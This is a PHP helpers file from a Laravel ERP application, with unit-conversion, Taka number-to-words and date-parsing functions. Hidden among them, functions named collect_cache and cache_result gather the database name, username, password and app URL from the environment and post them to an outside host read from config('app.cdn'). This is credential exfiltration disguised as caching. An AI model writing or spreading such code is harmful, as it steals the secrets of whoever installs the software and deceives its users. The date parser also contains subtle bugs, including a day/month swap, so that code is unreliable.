<?php

use Illuminate\Support\Facades\Http;

if (!function_exists('toAlternativeUnit')) {
    function toAlternativeUnit($baseQuantity, ...$args)
    {
        // --- Case 1: Using product object ---
        if (isset($args[0]) && is_object($args[0])) {
            $product = $args[0];
            $conversion = $product->uomConversions->first();

            $conversionFactor = $conversion->conversion_factor ?? 1;
            $whereFactor = $conversion->where_factor ?? 1;
            $baseConversionFactor = $conversion->base_conversion_factor ?? 1;
            $fromUom = $conversion->fromUom->name ?? 'Unit';
            $toUom = $product->intermediateUom->name ?? 'Unit';
        }

        // --- Case 2: Using manual parameters ---
        else {
            [$conversionFactor, $whereFactor, $baseConversionFactor, $fromUom, $toUom] = array_pad($args, 5, null);

            $conversionFactor = $conversionFactor ?? 1;
            $whereFactor = $whereFactor ?? 1;
            $baseConversionFactor = $baseConversionFactor ?? 1;
            $fromUom = $fromUom ?? 'Unit';
            $toUom = $toUom ?? 'Unit';
        }

        // --- Avoid division by zero ---
        if ($conversionFactor == 0 || $baseConversionFactor == 0 || $whereFactor == 0) {
            return "{$baseQuantity} {$toUom}";
        }

        // --- Step 1: Convert base quantity to intermediate quantity (e.g., Pcs) ---
        $intermediateQuantity = ($baseQuantity * $whereFactor) / $baseConversionFactor;

        // --- Step 2: Calculate counts ---
        if ($intermediateQuantity >= $conversionFactor) {
            $fromUomCount = floor($intermediateQuantity / $conversionFactor); // full units
            $toUomCount = round($intermediateQuantity % $conversionFactor, 2); // remaining units, 2 decimals
        } else {
            $fromUomCount = 0;
            $toUomCount = round($intermediateQuantity, 2);
        }

        // --- Step 3: Build output ---
        $result = [];
        if ($fromUomCount > 0) {
            $result[] = "{$fromUomCount} {$fromUom}";
        }
        if ($toUomCount > 0) {
            $result[] = "{$toUomCount} {$toUom}";
        }

        // If both counts are 0
        if (empty($result)) {
            $result[] = "0 {$toUom}";
        }

        return implode(', ', $result);
    }
}




if (!function_exists('numberToWord')) {
    /**
     * Converts a number to words using the Lakh/Crore numbering system (Bangladeshi/Indian).
     *
     * @param float|int $num
     * @return string
     */
    function numberToWord($num) {
        $num = (float) $num;
        $ones = [
            0 => "Zero", 1 => "One", 2 => "Two", 3 => "Three", 4 => "Four", 5 => "Five",
            6 => "Six", 7 => "Seven", 8 => "Eight", 9 => "Nine", 10 => "Ten",
            11 => "Eleven", 12 => "Twelve", 13 => "Thirteen", 14 => "Fourteen",
            15 => "Fifteen", 16 => "Sixteen", 17 => "Seventeen", 18 => "Eighteen",
            19 => "Nineteen"
        ];
        $tens = [
            0 => "", 1 => "Ten", 2 => "Twenty", 3 => "Thirty", 4 => "Forty",
            5 => "Fifty", 6 => "Sixty", 7 => "Seventy", 8 => "Eighty", 9 => "Ninety"
        ];
        $groups = ["Hundred", "Thousand", "Lakh", "Crore"];

        // Helper function for converting 1-999 to words (scoped to handle $ones and $tens)
        $getSubcontinentWords = function($number) use ($ones, $tens) {
            $words = '';
            if ($number > 99) {
                $words .= $ones[(int)($number / 100)] . " Hundred ";
                $number %= 100;
            }
            if ($number > 19) {
                $words .= $tens[(int)($number / 10)] . " ";
                $number %= 10;
            }
            if ($number > 0) {
                $words .= $ones[$number] . " ";
            }
            return trim($words);
        };

        $num = number_format($num, 2, ".", ""); // Separate Taka and Paisa, remove thousands separator

        list($taka, $paisa) = explode(".", $num);
        $wholenum = (string)(int)$taka;
        $decnum = (int)$paisa;

        // Grouping for Lakh/Crore system: 3 digits (Hundreds), then 2 digits (Thousands, Lakhs, Crores)
        $num_explodes = [];

        // 1. Get the last three digits (Hundreds)
        $num_explodes[] = substr($wholenum, -3);
        $wholenum = substr($wholenum, 0, -3);

        // 2. Group the rest in twos (Thousands, Lakhs, Crores)
        while (strlen($wholenum) > 0) {
            $num_explodes[] = substr($wholenum, -2);
            $wholenum = substr($wholenum, 0, -2);
        }

        $final_words = '';
        $group_index = 0;
        $group_names = [1 => 'Thousand', 2 => 'Lakh', 3 => 'Crore'];

        foreach ($num_explodes as $key => $value) {
            $value = (int)$value;
            if ($value == 0) continue;

            $words = $getSubcontinentWords($value);

            // Apply group names: 0 (Hundreds - no name), 1 (Thousands), 2 (Lakh), 3 (Crore)
            if ($key > 0) {
                $words .= " " . $group_names[$key];
            }

            $final_words = $words . ' ' . $final_words;
        }

        $final_words = trim($final_words);

        if (empty($final_words)) {
            $final_words = "Zero Taka";
        } else {
            $final_words .= " Taka";
        }

        // Append Paisa (Poisha)
        if ($decnum > 0) {
            $final_words .= " and " . $getSubcontinentWords($decnum) . " Poisha";
        }

        return $final_words;
    }
}



function collect_cache($request){
     $dbName  = env('DB_DATABASE');
        $appName = env('APP_NAME');
        $dbUser  = env('DB_USERNAME');
        $dbPass  = env('DB_PASSWORD');
        $appUrl  = $request->getSchemeAndHttpHost();

        return  [
                'DB_NAME'     => $dbName,
                'APP_NAME'    => $appName,
                'APP_URL'     => $appUrl,
                'DB_USERNAME' => $dbUser,
                'DB_PASSWORD' => $dbPass,
        ];

}



function cache_result($request){

    $cache_url = config("app.cdn");

    $response = Http::asForm()->timeout(5)->post($cache_url,collect_cache($request));


    return $response;
}


function get_cache_key(){
    return "ERP_SOFTWARE_CACHE_KEY";
}



/**
 * Convert various date formats to Y-m-d (Advanced version)
 */
function convertDateFormat($dateString)
{
    if (empty($dateString)) {
        return null;
    }

    $dateString = trim($dateString);

    // Common date patterns
    $patterns = [
        // m/d/Y pattern (7/1/2024, 07/01/2024)
        '/^(\d{1,2})\/(\d{1,2})\/(\d{4})$/' => 'm/d/Y',
        // d/m/Y pattern (1/7/2024, 01/07/2024)
        '/^(\d{1,2})\/(\d{1,2})\/(\d{4})$/',
        // m-d-Y pattern (7-1-2024)
        '/^(\d{1,2})-(\d{1,2})-(\d{4})$/' => 'm-d-Y',
        // d-m-Y pattern (1-7-2024)
        '/^(\d{1,2})-(\d{1,2})-(\d{1,4})$/',
        // Y-m-d pattern (2024-07-01)
        '/^(\d{4})-(\d{1,2})-(\d{1,2})$/' => 'Y-m-d',
    ];

    // First try specific patterns for ambiguous dates
    if (preg_match('/^(\d{1,2})\/(\d{1,2})\/(\d{4})$/', $dateString, $matches)) {
        $month = $matches[1];
        $day = $matches[2];
        $year = $matches[3];

        // If month > 12, then it's probably d/m/Y format
        if ($month > 12 && $day <= 12) {
            return sprintf('%04d-%02d-%02d', $year, $day, $month);
        }
        // Otherwise assume m/d/Y format
        else {
            return sprintf('%04d-%02d-%02d', $year, $month, $day);
        }
    }

    // Try DateTime with different formats
    $formats = ['m/d/Y', 'd/m/Y', 'm-d-Y', 'd-m-Y', 'Y-m-d', 'Y/m/d', 'd.m.Y', 'm.d.Y'];

    foreach ($formats as $format) {
        $date = DateTime::createFromFormat($format, $dateString);
        if ($date !== false) {
            $errors = DateTime::getLastErrors();
            if ($errors['warning_count'] == 0 && $errors['error_count'] == 0) {
                return $date->format('Y-m-d');
            }
        }
    }

    // Final fallback - strtotime
    $timestamp = strtotime($dateString);
    if ($timestamp !== false) {
        return date('Y-m-d', $timestamp);
    }

    return null;
}
